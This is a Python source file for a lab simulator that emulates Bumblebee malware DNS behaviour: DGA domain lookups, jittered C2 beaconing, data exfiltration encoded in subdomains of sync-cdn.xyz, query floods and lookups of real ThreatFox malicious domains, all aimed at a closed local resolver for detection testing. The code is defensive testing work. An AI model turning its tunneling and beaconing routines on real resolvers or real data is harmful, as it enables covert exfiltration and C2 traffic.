"""Attack simulator - sends Bumblebee-like DNS traffic to the LAB resolver only.

    python simulator.py normal    # a few legitimate lab lookups
    python simulator.py dga       # Bumblebee DGA: tries domains until the live C2 resolves
    python simulator.py beacon    # periodic check-ins to the live C2 (C2 heartbeat)
    python simulator.py tunnel    # data exfiltration encoded in long subdomains
    python simulator.py flood     # abnormal query volume from one host
    python simulator.py ioc       # look up real known-bad domains from the ThreatFox feed
    python simulator.py all       # full attack chain: normal -> dga -> beacon -> tunnel

Safety: every query goes to the closed lab resolver (default 127.0.0.1:5300),
which never forwards anything to the Internet. No real C2 is ever contacted.

Running inside a virtual machine (the "infected" host):
    python simulator.py dga --server 192.168.56.1      # IP of the host running dns_server.py
Only simulator.py, bumblebee_dga.py and config.py are needed in the VM, and no
extra packages: DNS packets are built with the standard library.
"""

import argparse
import base64
import json
import os
import random
import socket
import struct
import time

import bumblebee_dga
import config

SERVER = {"host": config.LAB_HOST, "port": config.LAB_PORT}
QTYPE_CODES = {"A": 1, "TXT": 16, "AAAA": 28}
RCODE_NAMES = {0: "NOERROR", 1: "FORMERR", 2: "SERVFAIL", 3: "NXDOMAIN",
               4: "NOTIMP", 5: "REFUSED"}


def build_query(domain, qtype="A", txid=None):
    """Raw DNS query packet (RFC 1035) - standard library only."""
    txid = random.randint(0, 0xFFFF) if txid is None else txid
    header = struct.pack(">HHHHHH", txid, 0x0100, 1, 0, 0, 0)   # RD flag, 1 question
    qname = b"".join(bytes([len(p)]) + p.encode() for p in domain.strip(".").split(".")) + b"\0"
    return txid, header + qname + struct.pack(">HH", QTYPE_CODES.get(qtype, 1), 1)


def _skip_name(data, offset):
    while True:
        length = data[offset]
        if length == 0:
            return offset + 1
        if length & 0xC0 == 0xC0:                 # compression pointer
            return offset + 2
        offset += length + 1


def parse_response(data, txid):
    """Return (rcode name, list of IPv4 answers)."""
    rid, flags, qd, an, _, _ = struct.unpack(">HHHHHH", data[:12])
    if rid != txid:
        raise ValueError("transaction ID mismatch")
    offset = 12
    for _ in range(qd):
        offset = _skip_name(data, offset) + 4
    answers = []
    for _ in range(an):
        offset = _skip_name(data, offset)
        rtype, _, _, rdlen = struct.unpack(">HHIH", data[offset:offset + 10])
        offset += 10
        if rtype == 1 and rdlen == 4:
            answers.append(socket.inet_ntoa(data[offset:offset + 4]))
        offset += rdlen
    return RCODE_NAMES.get(flags & 0xF, str(flags & 0xF)), answers


def query(domain, qtype="A", show=True):
    txid, packet = build_query(domain, qtype)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.settimeout(2)
        try:
            sock.sendto(packet, (SERVER["host"], SERVER["port"]))
            data, _ = sock.recvfrom(4096)
        except OSError as err:
            raise SystemExit(
                f"No answer from {SERVER['host']}:{SERVER['port']} ({err}). "
                "Is dns_server.py running there, and does the firewall allow UDP "
                f"{SERVER['port']}?")
    rcode, answers = parse_response(data, txid)
    if show:
        print(f"  {domain:40} {rcode:9} {' '.join(answers)}")
    return rcode, answers


def normal():
    print("[normal] legitimate lab lookups")
    for name in ["portal.test", "docs.test", "portal.test"]:
        query(name)
        time.sleep(0.3)


def dga(delay=0.05):
    print("[dga] Bumblebee-style DGA: 11 chars + .life, stop at first domain that resolves")
    for i, domain in enumerate(bumblebee_dga.generate(), 1):
        rcode, answers = query(domain, show=i <= 5 or bool(answers_hint(domain)))
        if rcode == "NOERROR" and answers:
            print(f"  -> C2 found after {i} attempts: {domain} = {answers[0]}")
            return domain
        time.sleep(delay)
    print("  -> no domain resolved (is the lab server using the same date?)")
    return None


def answers_hint(domain):
    return domain == bumblebee_dga.live_c2_domain()


def beacon(count=8, interval=10.0, jitter=0.05):
    c2 = bumblebee_dga.live_c2_domain()
    print(f"[beacon] {count} check-ins to {c2} every ~{interval}s (jitter {jitter:.0%})")
    for i in range(count):
        query(c2)
        if i < count - 1:
            time.sleep(interval * random.uniform(1 - jitter, 1 + jitter))


def tunnel(chunks=40):
    print(f"[tunnel] exfiltrating fake data in {chunks} long subdomains of sync-cdn.xyz")
    fake = os.urandom(chunks * 20)
    for i in range(chunks):
        chunk = base64.b32encode(fake[i * 20:(i + 1) * 20]).decode().rstrip("=").lower()
        query(f"{chunk}.{i}.sync-cdn.xyz", "TXT", show=i < 3)
        time.sleep(0.05)
    print("  ...")


def flood(count=400):
    print(f"[flood] {count} queries as fast as possible")
    for i in range(count):
        query(f"host{i}.portal.test", show=False)
    print("  done")


def ioc(limit=5):
    feed = config.DATA_DIR / "threatfox_feed.json"
    if not feed.exists():
        raise SystemExit("No ThreatFox feed yet - set ABUSECH_AUTH_KEY and run sniffer.py "
                         "or dns_server.py once so data/threatfox_feed.json is created.")
    iocs = json.loads(feed.read_text(encoding="utf-8"))["iocs"]
    domains = [i["ioc"] for i in iocs if i.get("ioc_type") == "domain"]
    bumblebee = [i["ioc"] for i in iocs
                 if i.get("ioc_type") == "domain" and "bumblebee" in str(i.get("malware")).lower()]
    picked = (bumblebee or domains)[:limit]
    print(f"[ioc] querying {len(picked)} known-malicious domains "
          f"({'Bumblebee' if bumblebee else 'any family'}) - lab resolver only")
    for name in picked:
        query(name)
        time.sleep(0.3)


def main():
    parser = argparse.ArgumentParser(description=__doc__,
                                     formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("mode", choices=["normal", "dga", "beacon", "tunnel", "flood", "ioc", "all"])
    parser.add_argument("--interval", type=float, default=10.0, help="beacon interval (s)")
    parser.add_argument("--count", type=int, default=8, help="number of beacons")
    parser.add_argument("--server", default=config.LAB_HOST,
                        help="lab DNS server IP (from a VM: the host's IP, e.g. 192.168.56.1)")
    parser.add_argument("--port", type=int, default=config.LAB_PORT)
    args = parser.parse_args()
    SERVER.update(host=args.server, port=args.port)
    print(f"Lab DNS server: {args.server}:{args.port}")

    if args.mode == "normal":
        normal()
    elif args.mode == "dga":
        dga()
    elif args.mode == "beacon":
        beacon(args.count, args.interval)
    elif args.mode == "tunnel":
        tunnel()
    elif args.mode == "flood":
        flood()
    elif args.mode == "ioc":
        ioc()
    else:
        normal(); dga(); beacon(args.count, args.interval); tunnel()


if __name__ == "__main__":
    main()
